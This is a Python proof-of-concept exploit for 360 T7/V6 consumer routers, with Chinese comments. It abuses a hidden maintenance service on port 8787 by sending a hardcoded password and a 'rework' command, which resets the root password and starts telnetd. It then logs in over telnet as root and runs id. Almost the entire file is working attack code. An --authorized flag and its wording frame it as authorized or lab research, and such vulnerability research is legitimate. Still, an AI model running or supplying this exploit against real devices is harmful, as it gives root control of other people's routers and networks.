#!/usr/bin/env python3
"""360T7 / 360V6 reworksrv 隐藏维护服务 PoC（授权目标 / 本地实验环境）

链路：
  1. TCP <target>:8787，服务端提示 Please enter password!!!
  2. 发送硬编码口令 12345678（正好 8 字节，不带换行）
  3. 发送 rework -> devinfo unset mptdone + /etc/init.d/mpt start
  4. mpt 将 root/360_user 口令重置为 12345678 并启动 telnetd
  5. telnet 以 root/12345678 登录，执行 id

用法：
  python exp.py <router-lan-ip> --authorized
  python exp.py 127.0.0.1 --authorized --telnet-port 2323   # 本地实验环境
"""

import argparse
import re
import socket
import sys
import time

IAC, DONT, DO, WONT, WILL, SB, SE = 255, 254, 253, 252, 251, 250, 240
ANSI = re.compile(rb"\x1b\][^\x07]*\x07|\x1b\[[0-9;?]*[A-Za-z]")


def recv_text(sock, timeout=10.0):
    sock.settimeout(timeout)
    try:
        return sock.recv(4096)
    except socket.timeout:
        return b""


def strip_iac(raw):
    out = bytearray()
    i = 0
    while i < len(raw):
        if raw[i] == IAC and i + 1 < len(raw):
            cmd = raw[i + 1]
            if cmd in (WILL, WONT, DO, DONT) and i + 2 < len(raw):
                i += 3
                continue
            if cmd == SB:
                end = raw.find(bytes([IAC, SE]), i + 2)
                i = end + 2 if end >= 0 else len(raw)
                continue
            i += 2
            continue
        out.append(raw[i])
        i += 1
    return bytes(out)


def show(label, raw):
    text = ANSI.sub(b"", strip_iac(raw)).replace(b"\x00", b"").decode("utf-8", "replace").strip()
    print("[%s] %s" % (label, text))


def reworks(host, port, password, timeout):
    sock = socket.create_connection((host, port), timeout=5)
    banner = recv_text(sock, timeout)
    show("banner", banner)
    if b"Please enter password" not in banner:
        sock.close()
        return False, False

    sock.sendall(password.encode())  # 协议要求正好 8 字节，不能带换行
    auth = recv_text(sock, timeout)
    show("auth", auth)
    if b"login successed" not in auth:
        sock.close()
        return False, False

    sock.sendall(b"rework")
    resp = recv_text(sock, timeout)
    show("rework", resp)
    sock.close()
    return True, b"rework successed" in resp


def telnet_read_until(sock, marker, timeout, count=1):
    buf = b""
    deadline = time.time() + timeout
    while buf.count(marker) < count and time.time() < deadline:
        sock.settimeout(max(0.1, deadline - time.time()))
        try:
            data = sock.recv(4096)
        except socket.timeout:
            break
        if not data:
            break
        buf += data
        reply = bytearray()
        i = 0
        while i < len(data):
            if data[i] == IAC and i + 1 < len(data):
                cmd = data[i + 1]
                if cmd in (WILL, WONT) and i + 2 < len(data):
                    reply += bytes([IAC, DONT, data[i + 2]])
                    i += 3
                    continue
                if cmd in (DO, DONT) and i + 2 < len(data):
                    reply += bytes([IAC, WONT, data[i + 2]])
                    i += 3
                    continue
                if cmd == SB:
                    end = data.find(bytes([IAC, SE]), i + 2)
                    i = end + 2 if end >= 0 else len(data)
                    continue
                i += 2
                continue
            i += 1
        if reply:
            sock.sendall(bytes(reply))
    return buf


def telnet_login(host, port, username, password, timeout):
    sock = socket.create_connection((host, port), timeout=5)
    prompt = telnet_read_until(sock, b"login:", timeout)
    show("telnet-login", prompt)
    if b"login:" not in prompt:
        sock.close()
        return ""

    sock.sendall(username.encode() + b"\r\n")
    pw_prompt = telnet_read_until(sock, b"Password:", timeout)
    show("telnet-password", pw_prompt)
    if b"Password:" not in pw_prompt:
        sock.close()
        return ""

    sock.sendall(password.encode() + b"\r\n")
    time.sleep(1.0)
    sock.sendall(b"id; echo __UID_DONE__\r\n")
    # 命令会被 pty 回显一次，marker 至少出现两次才算拿到真实输出
    out = telnet_read_until(sock, b"__UID_DONE__", timeout, count=2)
    sock.close()
    text = ANSI.sub(b"", strip_iac(out)).decode("utf-8", "replace").replace("\r", "")
    print("[telnet-shell]")
    for line in text.splitlines():
        if line.strip():
            print("  " + line.strip())
    return text


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("target", help="router LAN IP (授权目标或本地实验环境)")
    ap.add_argument("--reworks-port", type=int, default=8787)
    ap.add_argument("--telnet-port", type=int, default=23)
    ap.add_argument("--password", default="12345678")
    ap.add_argument("--username", default="root")
    ap.add_argument("--timeout", type=float, default=30.0)
    ap.add_argument("--authorized", action="store_true",
                    help="我拥有该设备或已获得书面授权")
    args = ap.parse_args()

    if not args.authorized:
        sys.exit("refusing: 仅限自有/书面授权目标或本地实验环境，需显式 --authorized")

    try:
        auth_ok, rework_ok = reworks(args.target, args.reworks_port,
                                     args.password, args.timeout)
        if not auth_ok:
            print("HARDCODED_AUTH=0")
            return 1
        print("HARDCODED_AUTH=1")
        print("REWORK_OK=%d" % (1 if rework_ok else 0))

        shell = telnet_login(args.target, args.telnet_port,
                             args.username, args.password, args.timeout)
        login_ok = "Password:" in shell or "uid=" in shell or "#" in shell
        root_ok = "uid=0(root)" in shell
        print("TELNET_LOGIN_OK=%d" % (1 if login_ok else 0))
        print("UID_0_ROOT=%d" % (1 if root_ok else 0))
        return 0 if (rework_ok and login_ok and root_ok) else 1
    except Exception as exc:  # noqa: BLE001
        print("FAIL=%s: %s" % (type(exc).__name__, exc))
        return 1


if __name__ == "__main__":
    sys.exit(main())
